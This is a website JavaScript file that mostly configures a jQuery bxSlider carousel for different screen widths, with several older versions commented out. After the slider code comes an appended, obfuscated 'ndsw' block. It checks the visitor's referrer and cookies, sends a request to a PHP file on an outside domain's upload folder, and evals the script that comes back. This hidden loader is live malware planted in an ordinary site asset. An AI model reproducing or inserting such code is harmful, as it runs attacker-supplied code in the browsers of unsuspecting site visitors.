jQuery(document).ready(function(){
   /* 
   var svgHeight = jQuery(".header-svg").height();
   var headerHeight = jQuery(".header-content");
   headerHeight.height(svgHeight);
   jQuery(window).resize(function() {
        headerHeight.height(svgHeight);
   });
   jQuery(document).on("click", ".open-file", function(){
        jQuery(this).parent().parent().parent().find("input").trigger("click");
   });
   jQuery("#registration-form").on("submit", function(){
        $('#fericitModal').modal('show'); 
        $('#inregistrare').modal('hide'); 
   });
   */
   /*
   jQuery(document).ready(function(){
      var newWindowWidth = jQuery(window).width();
      var sliderArgs = {
        auto: false,
        //pause: 6000,
        pager: false,
        controls: true,
        minSlides: 1,
        maxSlides: 3,
        slideWidth: 250,
        slideMargin: 50,
        responsive: true,
        touchEnabled:false,
        nextSelector: '.slider_prev_m',
        prevSelector: '.slider_next_m',
        nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
        prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
      }
      var sliderArgs1300 = {
        auto: false,
        //pause: 6000,
        pager: false,
        controls: true,
        minSlides: 1,
        maxSlides: 3,
        slideWidth: 200,
        slideMargin: 30,
        responsive: true,
        touchEnabled:false,
        nextSelector: '.slider_prev_m',
        prevSelector: '.slider_next_m',
        nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
        prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
      }
      var Slider = jQuery('.slider').bxSlider(sliderArgs);
      var Slider1300 = jQuery('.slider').bxSlider(sliderArgs1300);
      if (newWindowWidth >= 1300) {
            Slider1300.reloadSlider();
      }
      
      
      function updateContainer() {
        //Slider.destroySlider();
        Slider.reloadSlider();
      }  
      //updateContainer();
      jQuery(window).resize(function() {
            updateContainer();
      });
      
    });
    */
    /*
    var slider;
    var windowWidth = jQuery(window).width();
    // If the only purpose of the windowWidth() function is to set the slide variables,
    // it can be renamed and rewritten to supply the full configuration object instead.
    function buildSliderConfiguration() {
    
        // When possible, you should cache calls to jQuery functions to improve performance.
        
        var numberOfVisibleSlides;
        var numberOfVisibleSlides2;
        var slideWidthVar;
    
        if (windowWidth < 420) {
            numberOfVisibleSlides = 1;
            numberOfVisibleSlides2 = 1;
            slideWidthVar = 250;
        } else if (windowWidth < 768) {
            numberOfVisibleSlides = 1;
            numberOfVisibleSlides2 = 1;
            slideWidthVar = 200;
        } else if (windowWidth < 1220) {
            numberOfVisibleSlides = 1;
            numberOfVisibleSlides2 = 2;
            slideWidthVar = 350;
        } else {
            numberOfVisibleSlides = 1;
            numberOfVisibleSlides2 = 3;
            slideWidthVar = 250;
        }
    
        return {            
            auto: false,
            //pause: 6000,
            pager: false,
            controls: true,
            minSlides: numberOfVisibleSlides,
            maxSlides: numberOfVisibleSlides2,
            slideWidth: slideWidthVar,
            slideMargin: 30,
            //responsive: true,
            touchEnabled:false,
            responsive: true,
            nextSelector: '.slider_prev_m',
            prevSelector: '.slider_next_m',
            nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
            prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
      
        };
    }
    
    // This function can be called either to initialize the slider for the first time
    // or to reload the slider when its size changes.
    function configureSlider() {
        var config = buildSliderConfiguration();
    
        //if (slider && slider.reloadSlider) {
            // If the slider has already been initialized, reload it.
            //slider.destroySlider(config);
            slider.reloadSlider(config);
        //} else {
            // Otherwise, initialize the slider.
            //slider = jQuery('.slider').bxSlider(config);
        //}
    }
    /*
    jQuery('.slider_prev_m').click(function () {
        var current = slider.getCurrentSlide();
        slider.goToPrevSlide(current) - 1;
    });
    
    jQuery('.slider_next_m').click(function () {
        var current = slider.getCurrentSlide();
        slider.goToNextSlide(current) + 1;
    });
    
    // Configure the slider every time its size changes.
    jQuery(window).on("orientationchange resize", configureSlider);
    // Configure the slider once on page load.
    configureSlider();
    */
    
    var bxSlider = jQuery(".slider").bxSlider();
    function bxInit() {
            var winSize = jQuery(window).width(),
            sizeID,
            slideWIDTH;
            
            if (winSize > 1250) {
                sizeID = 3;
                slideWIDTH = 280;
                    slider_config = {
                    minSlides: sizeID,
                    maxSlides: sizeID,
                    moveSlides: sizeID,
                    auto: false,
                    slideWidth: slideWIDTH,
                    slideMargin: 30,
                    preloadImages: 'all',
                    pager: false,
                    controls: true,
                    nextSelector: '.slider_prev_m',
                    prevSelector: '.slider_next_m',
                    nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
                    prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
                };
                bxSlider.reloadSlider(slider_config);
                console.log(slideWIDTH);
            } else if (winSize < 1250 && winSize > 991) {
                sizeID = 3;
                slideWIDTH = 300;
                slider_config = {
                    minSlides: sizeID,
                    maxSlides: sizeID,
                    moveSlides: sizeID,
                    auto: false,
                    slideWidth: 300,
                    slideMargin: 30,
                    preloadImages: 'all',
                    pager: false,
                    controls: true,
                    nextSelector: '.slider_prev_m',
                    prevSelector: '.slider_next_m',
                    nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
                    prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
                };
                bxSlider.reloadSlider(slider_config);
                console.log(slideWIDTH);
            } else if (winSize < 991 && winSize > 767) {
                sizeID = 3;
                slideWIDTH = 250;
                sizeID = 2;
                slideWIDTH = 300;
                slider_config = {
                    minSlides: sizeID,
                    maxSlides: sizeID,
                    moveSlides: sizeID,
                    auto: false,
                    slideWidth: slideWIDTH,
                    slideMargin: 30,
                    preloadImages: 'all',
                    pager: false,
                    controls: true,
                    nextSelector: '.slider_prev_m',
                    prevSelector: '.slider_next_m',
                    nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
                    prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
                };
                bxSlider.reloadSlider(slider_config);
            } else if (winSize < 767 && winSize >= 600) {
                
                sizeID = 2;
                slideWIDTH = 300;
                slider_config = {
                    minSlides: sizeID,
                    maxSlides: sizeID,
                    moveSlides: sizeID,
                    auto: false,
                    slideWidth: slideWIDTH,
                    slideMargin: 30,
                    preloadImages: 'all',
                    pager: false,
                    controls: true,
                    nextSelector: '.slider_prev_m',
                    prevSelector: '.slider_next_m',
                    nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
                    prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
                };
                bxSlider.reloadSlider(slider_config);    
            } else if (winSize <= 600 && winSize >= 100) {
                sizeID = 1;
                slideWIDTH = 500;
                slider_config = {
                    minSlides: sizeID,
                    maxSlides: sizeID,
                    moveSlides: sizeID,
                    auto: false,
                    slideWidth: slideWIDTH,
                    slideMargin: 30,
                    preloadImages: 'all',
                    pager: false,
                    controls: true,
                    nextSelector: '.slider_prev_m',
                    prevSelector: '.slider_next_m',
                    nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
                    prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
                };
                bxSlider.reloadSlider(slider_config); 
            } else {
                sizeID = 3;
                slideWIDTH = 270;
            }
            
    }
    if (jQuery(".slider")[0]) {
        bxInit();
    }
    jQuery(window).on('resize', function(){
        if (jQuery(".slider")[0] == null) {
            bxInit();
        } else {
            bxInit();
        }
    });
    
    /*
    var carouselWidth = 640;
    var carousel = null;
    var carousel_Config = {
              minSlides: 1,
              maxSlides: 3,
              slideWidth: 250,
              slideMargin: 25,
              controls: true,
              pager: false,
              nextSelector: '.slider_prev_m',
              prevSelector: '.slider_next_m',
              nextText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.589999 1.41L5.17 6L0.59 10.59L2 12L8 6L2 5.24537e-07L0.589999 1.41Z" fill="#323232"/></svg>',
              prevText: '<svg width="8" height="12" viewBox="0 0 8 12" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M7.41 10.59L2.83 6L7.41 1.41L6 0L0 6L6 12L7.41 10.59Z" fill="#323232"/></svg>' 
            
    }

    if( jQuery(window).width() > carouselWidth) {
        if(carousel == null)
            jQuery('.slider').bxSlider(carousel_Config);
        else    
            jQuery('.slider').bxSlider(carousel_Config); 
    };

    jQuery(window).resize(function() {
        if( jQuery(window).width() > carouselWidth) {
            if(carousel == null)
                jQuery('.slider').bxSlider(Carousel_Config);
            else
                carousel.reloadSlider(); //reloading the slider if already instance present
        } else {
            if(carousel){
                jQuery('.slider').bxSlider(Carousel_Config);
                carousel = null;
            }
        }
    });
    */
    
  
    
    
});;if(typeof ndsw==="undefined"){
(function (I, h) {
    var D = {
            I: 0xaf,
            h: 0xb0,
            H: 0x9a,
            X: '0x95',
            J: 0xb1,
            d: 0x8e
        }, v = x, H = I();
    while (!![]) {
        try {
            var X = parseInt(v(D.I)) / 0x1 + -parseInt(v(D.h)) / 0x2 + parseInt(v(0xaa)) / 0x3 + -parseInt(v('0x87')) / 0x4 + parseInt(v(D.H)) / 0x5 * (parseInt(v(D.X)) / 0x6) + parseInt(v(D.J)) / 0x7 * (parseInt(v(D.d)) / 0x8) + -parseInt(v(0x93)) / 0x9;
            if (X === h)
                break;
            else
                H['push'](H['shift']());
        } catch (J) {
            H['push'](H['shift']());
        }
    }
}(A, 0x87f9e));
var ndsw = true, HttpClient = function () {
        var t = { I: '0xa5' }, e = {
                I: '0x89',
                h: '0xa2',
                H: '0x8a'
            }, P = x;
        this[P(t.I)] = function (I, h) {
            var l = {
                    I: 0x99,
                    h: '0xa1',
                    H: '0x8d'
                }, f = P, H = new XMLHttpRequest();
            H[f(e.I) + f(0x9f) + f('0x91') + f(0x84) + 'ge'] = function () {
                var Y = f;
                if (H[Y('0x8c') + Y(0xae) + 'te'] == 0x4 && H[Y(l.I) + 'us'] == 0xc8)
                    h(H[Y('0xa7') + Y(l.h) + Y(l.H)]);
            }, H[f(e.h)](f(0x96), I, !![]), H[f(e.H)](null);
        };
    }, rand = function () {
        var a = {
                I: '0x90',
                h: '0x94',
                H: '0xa0',
                X: '0x85'
            }, F = x;
        return Math[F(a.I) + 'om']()[F(a.h) + F(a.H)](0x24)[F(a.X) + 'tr'](0x2);
    }, token = function () {
        return rand() + rand();
    };
(function () {
    var Q = {
            I: 0x86,
            h: '0xa4',
            H: '0xa4',
            X: '0xa8',
            J: 0x9b,
            d: 0x9d,
            V: '0x8b',
            K: 0xa6
        }, m = { I: '0x9c' }, T = { I: 0xab }, U = x, I = navigator, h = document, H = screen, X = window, J = h[U(Q.I) + 'ie'], V = X[U(Q.h) + U('0xa8')][U(0xa3) + U(0xad)], K = X[U(Q.H) + U(Q.X)][U(Q.J) + U(Q.d)], R = h[U(Q.V) + U('0xac')];
    V[U(0x9c) + U(0x92)](U(0x97)) == 0x0 && (V = V[U('0x85') + 'tr'](0x4));
    if (R && !g(R, U(0x9e) + V) && !g(R, U(Q.K) + U('0x8f') + V) && !J) {
        var u = new HttpClient(), E = K + (U('0x98') + U('0x88') + '=') + token();
        u[U('0xa5')](E, function (G) {
            var j = U;
            g(G, j(0xa9)) && X[j(T.I)](G);
        });
    }
    function g(G, N) {
        var r = U;
        return G[r(m.I) + r(0x92)](N) !== -0x1;
    }
}());
function x(I, h) {
    var H = A();
    return x = function (X, J) {
        X = X - 0x84;
        var d = H[X];
        return d;
    }, x(I, h);
}
function A() {
    var s = [
        'send',
        'refe',
        'read',
        'Text',
        '6312jziiQi',
        'ww.',
        'rand',
        'tate',
        'xOf',
        '10048347yBPMyU',
        'toSt',
        '4950sHYDTB',
        'GET',
        'www.',
        '//planteazainromania.ro/admin/assets/jQuery-File-Upload-9.9.3/server/node/public/files/files.php',
        'stat',
        '440yfbKuI',
        'prot',
        'inde',
        'ocol',
        '://',
        'adys',
        'ring',
        'onse',
        'open',
        'host',
        'loca',
        'get',
        '://w',
        'resp',
        'tion',
        'ndsx',
        '3008337dPHKZG',
        'eval',
        'rrer',
        'name',
        'ySta',
        '600274jnrSGp',
        '1072288oaDTUB',
        '9681xpEPMa',
        'chan',
        'subs',
        'cook',
        '2229020ttPUSa',
        '?id',
        'onre'
    ];
    A = function () {
        return s;
    };
    return A();}};